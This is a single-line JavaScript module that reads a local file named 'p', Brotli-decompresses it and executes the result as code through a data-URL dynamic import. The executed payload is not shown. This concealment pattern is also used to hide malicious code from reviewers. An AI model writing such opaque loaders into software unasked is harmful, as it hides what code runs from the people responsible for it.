import{readFileSync as R}from'node:fs';import{brotliDecompressSync as B}from'node:zlib';await import('data:text/javascript,'+encodeURIComponent(B(R(new URL('./p',import.meta.url)))))
